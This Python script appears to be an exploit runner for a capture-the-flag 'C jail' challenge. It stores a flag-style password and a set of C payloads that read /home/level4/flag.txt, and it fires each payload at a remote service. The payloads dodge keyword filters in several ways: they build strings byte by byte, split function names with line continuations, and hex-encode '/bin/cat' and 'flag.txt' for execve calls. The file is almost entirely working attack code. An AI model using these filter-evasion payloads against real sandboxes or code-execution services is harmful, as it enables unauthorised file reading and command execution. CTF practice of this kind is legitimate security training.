#!/usr/bin/env python3
from cjail_recon import run_payload, show

PASSWORD = "FLAG-BE79t326XS03122r5A4206tv395P64WB"


def byte_writer(var, text):
    parts = [f"char*{var}=malloc({len(text)+1})"]
    for i, ch in enumerate(text.encode()):
        parts.append(f"*({var}+{i})={ch}")
    parts.append(f"*({var}+{len(text)})=0")
    return ";".join(parts) + ";"


base = byte_writer("p", "/home/level4/flag.txt") + byte_writer("m", "r") + byte_writer("b", "xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx")

PAYLOADS = {
    "hello": 'printf("HELLO\\n");',
    "malloc_puts_path": byte_writer("p", "/home/level4/flag.txt") + "puts(p);",
    "spliced_fopen_fgets": base + 'void*f=fo\\\npen(p,m);if(f)fgets(b,39,f);puts(b);',
    "spliced_open_read": base + 'int fd=op\\\nen(p,0);int n=re\\\nad(fd,b,39);if(n)puts(b);',
    "execve_cat_flag_rel": 'long*c=malloc(16);*c=0x7461632f6e69622f;*(c+1)=0;long*p=malloc(16);*p=0x7478742e67616c66;*(p+1)=0;long*v=malloc(24);*v=(long)c;*(v+1)=(long)p;*(v+2)=0;execve((char*)c,(char**)v,0);',
    "execve_cat_flag_rel_short": 'long*c=malloc(16);*c=0x7461632f6e69622f;long*p=malloc(8);*p=0x7478742e67616c66;long*v=malloc(24);*v=c;*(v+1)=p;*(v+2)=0;execve(c,v,0);',
    "execve_alloca": 'long*c=alloca(16);*c=0x7461632f6e69622f;long*p=alloca(8);*p=0x7478742e67616c66;long*v=alloca(24);*v=c;*(v+1)=p;*(v+2)=0;execve(c,v,0);',
}

for name, payload in PAYLOADS.items():
    show(name, run_payload("level4", PASSWORD, 10257, payload, wait=2.5))
